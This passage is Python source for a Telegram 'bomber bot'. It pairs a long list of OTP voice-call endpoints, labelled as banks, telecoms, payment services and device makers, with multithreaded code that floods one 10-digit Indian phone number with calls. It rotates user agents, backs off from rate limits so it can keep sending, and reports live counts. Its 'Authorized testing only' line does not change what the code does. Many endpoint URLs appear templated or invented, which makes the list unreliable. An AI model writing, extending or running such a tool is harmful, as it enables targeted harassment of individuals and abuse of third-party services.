    {"url": "https://api.azarlive.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.azarlive.com", "Content-Type": "application/json", "Origin": "https://www.azarlive.com", "Referer": "https://www.azarlive.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.bigo.tv/v1/otp/call", "method": "POST", "headers": {"Host": "api.bigo.tv", "Content-Type": "application/json", "Origin": "https://www.bigo.tv", "Referer": "https://www.bigo.tv/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.migo.tv/v1/otp/call", "method": "POST", "headers": {"Host": "api.migo.tv", "Content-Type": "application/json", "Origin": "https://www.migo.tv", "Referer": "https://www.migo.tv/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.vimeo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.vimeo.com", "Content-Type": "application/json", "Origin": "https://vimeo.com", "Referer": "https://vimeo.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.dailymotion.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.dailymotion.com", "Content-Type": "application/json", "Origin": "https://www.dailymotion.com", "Referer": "https://www.dailymotion.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.twitch.tv/v1/otp/call", "method": "POST", "headers": {"Host": "api.twitch.tv", "Content-Type": "application/json", "Origin": "https://www.twitch.tv", "Referer": "https://www.twitch.tv/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.mixer.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.mixer.com", "Content-Type": "application/json", "Origin": "https://mixer.com", "Referer": "https://mixer.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.periscope.tv/v1/otp/call", "method": "POST", "headers": {"Host": "api.periscope.tv", "Content-Type": "application/json", "Origin": "https://www.periscope.tv", "Referer": "https://www.periscope.tv/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.younow.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.younow.com", "Content-Type": "application/json", "Origin": "https://www.younow.com", "Referer": "https://www.younow.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.live.me/v1/otp/call", "method": "POST", "headers": {"Host": "api.live.me", "Content-Type": "application/json", "Origin": "https://www.live.me", "Referer": "https://www.live.me/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.17live.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.17live.com", "Content-Type": "application/json", "Origin": "https://17.live", "Referer": "https://17.live/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.momo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.momo.com", "Content-Type": "application/json", "Origin": "https://www.momo.com", "Referer": "https://www.momo.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.zalo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.zalo.com", "Content-Type": "application/json", "Origin": "https://zalo.me", "Referer": "https://zalo.me/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.viber.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.viber.com", "Content-Type": "application/json", "Origin": "https://www.viber.com", "Referer": "https://www.viber.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.imo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.imo.com", "Content-Type": "application/json", "Origin": "https://imo.im", "Referer": "https://imo.im/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.tango.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.tango.com", "Content-Type": "application/json", "Origin": "https://www.tango.com", "Referer": "https://www.tango.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.skype.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.skype.com", "Content-Type": "application/json", "Origin": "https://www.skype.com", "Referer": "https://www.skype.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.wire.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.wire.com", "Content-Type": "application/json", "Origin": "https://wire.com", "Referer": "https://wire.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.messenger.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.messenger.com", "Content-Type": "application/json", "Origin": "https://www.messenger.com", "Referer": "https://www.messenger.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.hike.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.hike.com", "Content-Type": "application/json", "Origin": "https://www.hike.com", "Referer": "https://www.hike.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.jio.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.jio.com", "Content-Type": "application/json", "Origin": "https://www.jio.com", "Referer": "https://www.jio.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.airtel.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.airtel.com", "Content-Type": "application/json", "Origin": "https://www.airtel.in", "Referer": "https://www.airtel.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.vi.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.vi.com", "Content-Type": "application/json", "Origin": "https://www.vi.in", "Referer": "https://www.vi.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.bsnl.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.bsnl.com", "Content-Type": "application/json", "Origin": "https://www.bsnl.co.in", "Referer": "https://www.bsnl.co.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.tatasky.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.tatasky.com", "Content-Type": "application/json", "Origin": "https://www.tatasky.com", "Referer": "https://www.tatasky.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.dishtv.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.dishtv.com", "Content-Type": "application/json", "Origin": "https://www.dishtv.in", "Referer": "https://www.dishtv.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.sundirect.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.sundirect.com", "Content-Type": "application/json", "Origin": "https://www.sundirect.in", "Referer": "https://www.sundirect.in/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.videocon.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.videocon.com", "Content-Type": "application/json", "Origin": "https://www.videocon.com", "Referer": "https://www.videocon.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.reliance.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.reliance.com", "Content-Type": "application/json", "Origin": "https://www.reliance.com", "Referer": "https://www.reliance.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.adani.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.adani.com", "Content-Type": "application/json", "Origin": "https://www.adani.com", "Referer": "https://www.adani.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.godrej.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.godrej.com", "Content-Type": "application/json", "Origin": "https://www.godrej.com", "Referer": "https://www.godrej.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.hinduja.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.hinduja.com", "Content-Type": "application/json", "Origin": "https://www.hinduja.com", "Referer": "https://www.hinduja.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.icicibank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.icicibank.com", "Content-Type": "application/json", "Origin": "https://www.icicibank.com", "Referer": "https://www.icicibank.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.hdfcbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.hdfcbank.com", "Content-Type": "application/json", "Origin": "https://www.hdfcbank.com", "Referer": "https://www.hdfcbank.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.sbicard.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.sbicard.com", "Content-Type": "application/json", "Origin": "https://www.sbicard.com", "Referer": "https://www.sbicard.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.axisbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.axisbank.com", "Content-Type": "application/json", "Origin": "https://www.axisbank.com", "Referer": "https://www.axisbank.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.kotakbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.kotakbank.com", "Content-Type": "application/json", "Origin": "https://www.kotak.com", "Referer": "https://www.kotak.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.yesbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.yesbank.com", "Content-Type": "application/json", "Origin": "https://www.yesbank.in", "Referer": "https://www.yesbank.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.idfcbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.idfcbank.com", "Content-Type": "application/json", "Origin": "https://www.idfcbank.com", "Referer": "https://www.idfcbank.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.rblbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.rblbank.com", "Content-Type": "application/json", "Origin": "https://www.rblbank.com", "Referer": "https://www.rblbank.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.indusind.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.indusind.com", "Content-Type": "application/json", "Origin": "https://www.indusind.com", "Referer": "https://www.indusind.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.federalbank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.federalbank.com", "Content-Type": "application/json", "Origin": "https://www.federalbank.co.in", "Referer": "https://www.federalbank.co.in/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.citibank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.citibank.com", "Content-Type": "application/json", "Origin": "https://www.citibank.com", "Referer": "https://www.citibank.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.hsbc.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.hsbc.com", "Content-Type": "application/json", "Origin": "https://www.hsbc.com", "Referer": "https://www.hsbc.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.standardchartered.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.standardchartered.com", "Content-Type": "application/json", "Origin": "https://www.sc.com", "Referer": "https://www.sc.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.dbs.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.dbs.com", "Content-Type": "application/json", "Origin": "https://www.dbs.com", "Referer": "https://www.dbs.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.ubank.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.ubank.com", "Content-Type": "application/json", "Origin": "https://www.ubank.com", "Referer": "https://www.ubank.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.paypal.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.paypal.com", "Content-Type": "application/json", "Origin": "https://www.paypal.com", "Referer": "https://www.paypal.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.stripe.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.stripe.com", "Content-Type": "application/json", "Origin": "https://stripe.com", "Referer": "https://stripe.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.razorpay.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.razorpay.com", "Content-Type": "application/json", "Origin": "https://razorpay.com", "Referer": "https://razorpay.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.pineperks.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.pineperks.com", "Content-Type": "application/json", "Origin": "https://www.pineperks.com", "Referer": "https://www.pineperks.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.freecharge.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.freecharge.com", "Content-Type": "application/json", "Origin": "https://www.freecharge.com", "Referer": "https://www.freecharge.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.mobikwik.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.mobikwik.com", "Content-Type": "application/json", "Origin": "https://www.mobikwik.com", "Referer": "https://www.mobikwik.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.airtelpay.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.airtelpay.com", "Content-Type": "application/json", "Origin": "https://www.airtelpay.com", "Referer": "https://www.airtelpay.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.jiopay.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.jiopay.com", "Content-Type": "application/json", "Origin": "https://www.jiopay.com", "Referer": "https://www.jiopay.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.amazonpay.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.amazonpay.com", "Content-Type": "application/json", "Origin": "https://www.amazonpay.com", "Referer": "https://www.amazonpay.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.googlepay.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.googlepay.com", "Content-Type": "application/json", "Origin": "https://pay.google.com", "Referer": "https://pay.google.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.apple.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.apple.com", "Content-Type": "application/json", "Origin": "https://appleid.apple.com", "Referer": "https://appleid.apple.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.samsung.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.samsung.com", "Content-Type": "application/json", "Origin": "https://account.samsung.com", "Referer": "https://account.samsung.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.xiaomi.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.xiaomi.com", "Content-Type": "application/json", "Origin": "https://account.xiaomi.com", "Referer": "https://account.xiaomi.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.oppo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.oppo.com", "Content-Type": "application/json", "Origin": "https://id.oppo.com", "Referer": "https://id.oppo.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.vivo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.vivo.com", "Content-Type": "application/json", "Origin": "https://id.vivo.com", "Referer": "https://id.vivo.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.oneplus.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.oneplus.com", "Content-Type": "application/json", "Origin": "https://account.oneplus.com", "Referer": "https://account.oneplus.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.realme.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.realme.com", "Content-Type": "application/json", "Origin": "https://account.realme.com", "Referer": "https://account.realme.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.nokia.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.nokia.com", "Content-Type": "application/json", "Origin": "https://account.nokia.com", "Referer": "https://account.nokia.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.lenovo.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.lenovo.com", "Content-Type": "application/json", "Origin": "https://account.lenovo.com", "Referer": "https://account.lenovo.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.hp.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.hp.com", "Content-Type": "application/json", "Origin": "https://account.hp.com", "Referer": "https://account.hp.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
    {"url": "https://api.dell.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.dell.com", "Content-Type": "application/json", "Origin": "https://account.dell.com", "Referer": "https://account.dell.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "via": "call"}},
    {"url": "https://api.asus.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.asus.com", "Content-Type": "application/json", "Origin": "https://account.asus.com", "Referer": "https://account.asus.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "delivery": "voice"}},
    {"url": "https://api.acer.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.acer.com", "Content-Type": "application/json", "Origin": "https://account.acer.com", "Referer": "https://account.acer.com/login"}, "json": {"phone": "REPLACE_WITH_TARGET", "method": "call"}},
    {"url": "https://api.msi.com/v1/otp/call", "method": "POST", "headers": {"Host": "api.msi.com", "Content-Type": "application/json", "Origin": "https://account.msi.com", "Referer": "https://account.msi.com/login"}, "json": {"mobile": "REPLACE_WITH_TARGET", "type": "voice"}},
]

endpoints.extend(extra_endpoints)
endpoints.extend(call_endpoints)


# ══════════════════════════════════════════════════════════════
# CORE STATE
# ══════════════════════════════════════════════════════════════
state = {
    "sent": 0,
    "failed": 0,
    "rate_limited": 0,
    "running": False,
    "target": None,
    "threads": 0,
}
_lock = threading.Lock()
_stop = threading.Event()
_threads = []


def substitute(data, target):
    if isinstance(data, dict):
        return {k: substitute(v, target) for k, v in data.items()}
    if isinstance(data, list):
        return [substitute(i, target) for i in data]
    if isinstance(data, str):
        return data.replace("REPLACE_WITH_TARGET", target)
    return data


def build_headers(base_headers):
    h = dict(base_headers) if base_headers else {}
    h["User-Agent"] = random.choice(user_agents)
    return h


def worker(target, stop_event):
    session = requests.Session()
    session.mount("http://", HTTPAdapter(pool_connections=20, pool_maxsize=20))
    session.mount("https://", HTTPAdapter(pool_connections=20, pool_maxsize=20))
    cooldown = {}

    while not stop_event.is_set():
        ep = None
        attempts = 0
        while ep is None and attempts < 50:
            candidate = random.choice(endpoints)
            url = candidate["url"]
            if url in cooldown and time.time() < cooldown[url]:
                attempts += 1
                time.sleep(0.1)
                continue
            ep = candidate
            break

        if ep is None:
            time.sleep(2)
            continue

        url = ep["url"]
        method = ep["method"]
        headers = build_headers(ep.get("headers"))
        json_payload = substitute(ep.get("json"), target) if "json" in ep else None
        data_payload = substitute(ep.get("data"), target) if "data" in ep else None

        try:
            if method == "POST":
                resp = session.post(
                    url, headers=headers, json=json_payload,
                    data=data_payload, timeout=10
                )
            elif method == "PUT":
                resp = session.put(
                    url, headers=headers, json=json_payload, timeout=10
                )
            elif method == "GET":
                resp = session.get(url, headers=headers, timeout=10)
            else:
                continue

            with _lock:
                if resp.status_code == 429:
                    state["rate_limited"] += 1
                    cooldown[url] = time.time() + 120
                elif 200 <= resp.status_code < 300:
                    state["sent"] += 1
                else:
                    state["failed"] += 1
                    if resp.status_code in (400, 401, 403, 404, 405, 410, 422):
                        cooldown[url] = time.time() + 60

            if resp.status_code >= 400:
                time.sleep(random.uniform(1.0, 3.0))
            else:
                time.sleep(random.uniform(0.5, 1.5))

        except Exception:
            with _lock:
                state["failed"] += 1
            cooldown[url] = time.time() + 60
            time.sleep(1)


def start_core(target: str, thread_count: int) -> bool:
    if state["running"]:
        return False
    _stop.clear()
    with _lock:
        state.update(
            sent=0, failed=0, rate_limited=0,
            target=target, threads=thread_count, running=True,
        )
    _threads.clear()
    for _ in range(thread_count):
        t = threading.Thread(target=worker, args=(target, _stop), daemon=True)
        t.start()
        _threads.append(t)
    return True


def stop_core() -> bool:
    if not state["running"]:
        return False
    state["running"] = False
    _stop.set()
    return True


def snapshot() -> dict:
    with _lock:
        return dict(state)


# ══════════════════════════════════════════════════════════════
# KEYBOARDS
# ══════════════════════════════════════════════════════════════
def bottom_menu():
    kb = [
        [KeyboardButton("💣 Bomb"), KeyboardButton("🛑 Stop")],
        [KeyboardButton("📊 Stats"), KeyboardButton("❓ Help")],
    ]
    return ReplyKeyboardMarkup(kb, resize_keyboard=True)


def inline_menu():
    rows = [
        [InlineKeyboardButton("💣 Start Bomb", callback_data="bomb")],
        [InlineKeyboardButton("🛑 Stop", callback_data="stop"),
         InlineKeyboardButton("📊 Stats", callback_data="stats")],
    ]
    return InlineKeyboardMarkup(rows)


SESSIONS = {}


def fmt_stats(s: dict) -> str:
    return (
        f"Target: +91{s.get('target') or '-'}\n"
        f"Threads: {s.get('threads', 0)}\n"
        f"Sent: {s.get('sent', 0)}\n"
        f"Failed: {s.get('failed', 0)}\n"
        f"Rate limited: {s.get('rate_limited', 0)}\n"
        f"Endpoints: {len(endpoints)}\n"
        f"Running: {s.get('running')}"
    )


async def stats_loop(chat_id, msg):
    while True:
        s = snapshot()
        try:
            await msg.edit_text(fmt_stats(s))
        except Exception:
            pass
        if not s["running"]:
            break
        await asyncio.sleep(STATS_REFRESH)


async def launch_bomb(reply_fn, chat_id, number, threads):
    if snapshot()["running"]:
        await reply_fn("Already running. /stop pehle.")
        return
    if not start_core(number, threads):
        await reply_fn("Start nahi hua.")
        return
    msg = await reply_fn(fmt_stats(snapshot()), reply_markup=inline_menu())
    task = asyncio.create_task(stats_loop(chat_id, msg))
    SESSIONS[chat_id] = {"awaiting": False, "task": task}


# ══════════════════════════════════════════════════════════════
# HANDLERS
# ══════════════════════════════════════════════════════════════
async def start_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "Bomber bot online.", reply_markup=bottom_menu()
    )
    await update.message.reply_text("Controls:", reply_markup=inline_menu())


async def help_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "• 💣 Bomb → 10-digit number bhejo\n"
        "• /bomb 9876543210 [threads]\n"
        "• 🛑 Stop = band karo\n"
        "• 📊 Stats = live counters\n\n"
        "Authorized testing only.",
        reply_markup=bottom_menu(),
    )


async def bomb_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    args = ctx.args
    if not args:
        await update.message.reply_text("Usage: /bomb 9876543210 [threads]")
        return
    number = "".join(c for c in args[0] if c.isdigit())
    if len(number) != 10:
        await update.message.reply_text("10 digit number chahiye.")
        return
    threads = DEFAULT_THREADS
    if len(args) > 1 and args[1].isdigit():
        threads = max(10, min(MAX_THREADS, int(args[1])))

    async def reply(txt, reply_markup=None):
        return await update.message.reply_text(txt, reply_markup=reply_markup)

    await launch_bomb(reply, update.effective_chat.id, number, threads)


async def stop_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if stop_core():
        await update.message.reply_text("Stopping...", reply_markup=bottom_menu())
    else:
        await update.message.reply_text(
            "Kuch chal nahi raha.", reply_markup=bottom_menu()
        )


async def stats_cmd(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        fmt_stats(snapshot()), reply_markup=bottom_menu()
    )


async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    text = update.message.text.strip()
    chat_id = update.effective_chat.id
    sess = SESSIONS.setdefault(chat_id, {"awaiting": False})

    if text == "💣 Bomb":
        sess["awaiting"] = True
        await update.message.reply_text(
            "10-digit number bhejo (bina +91):", reply_markup=bottom_menu()
        )
        return
    if text == "🛑 Stop":
        await stop_cmd(update, ctx)
        return
    if text == "📊 Stats":
        await stats_cmd(update, ctx)
        return
    if text == "❓ Help":
        await help_cmd(update, ctx)
        return

    if sess.get("awaiting"):
        digits = "".join(c for c in text if c.isdigit())
        if len(digits) != 10:
            await update.message.reply_text(
                "Exactly 10 digits chahiye.", reply_markup=bottom_menu()
            )
            return
        sess["awaiting"] = False

        async def reply(txt, reply_markup=None):
            return await update.message.reply_text(txt, reply_markup=reply_markup)

        await launch_bomb(reply, chat_id, digits, DEFAULT_THREADS)
        return

    await update.message.reply_text(
        "Menu use karo ya /bomb 9876543210 likho.",
        reply_markup=bottom_menu(),
    )


async def on_callback(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    chat_id = q.message.chat_id
    sess = SESSIONS.setdefault(chat_id, {"awaiting": False})

    if q.data == "bomb":
        sess["awaiting"] = True
        await q.edit_message_text(
            "10-digit number bhejo (bina +91):", reply_markup=inline_menu()
        )
        return
    if q.data == "stop":
        stopped = stop_core()
        await q.edit_message_text(
            "Stopped." if stopped else "Kuch chal nahi raha.",
            reply_markup=inline_menu(),
        )
        return
    if q.data == "stats":
        await q.edit_message_text(
            fmt_stats(snapshot()), reply_markup=inline_menu()
        )
        return


async def on_error(update, ctx):
    log.exception("error: %s", ctx.error)


async def post_init(app: Application):
    await app.bot.set_my_commands([
        BotCommand("start", "Open menu"),
        BotCommand("bomb", "/bomb <10-digit> [threads]"),
        BotCommand("stop", "Stop bombing"),
        BotCommand("stats", "Live counters"),
        BotCommand("help", "How to use"),
    ])


# ══════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════
def main():
    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(post_init)
        .build()
    )
    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("help", help_cmd))
    app.add_handler(CommandHandler("bomb", bomb_cmd))
    app.add_handler(CommandHandler("stop", stop_cmd))
    app.add_handler(CommandHandler("stats", stats_cmd))
    app.add_handler(CallbackQueryHandler(on_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    app.add_error_handler(on_error)
    app.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
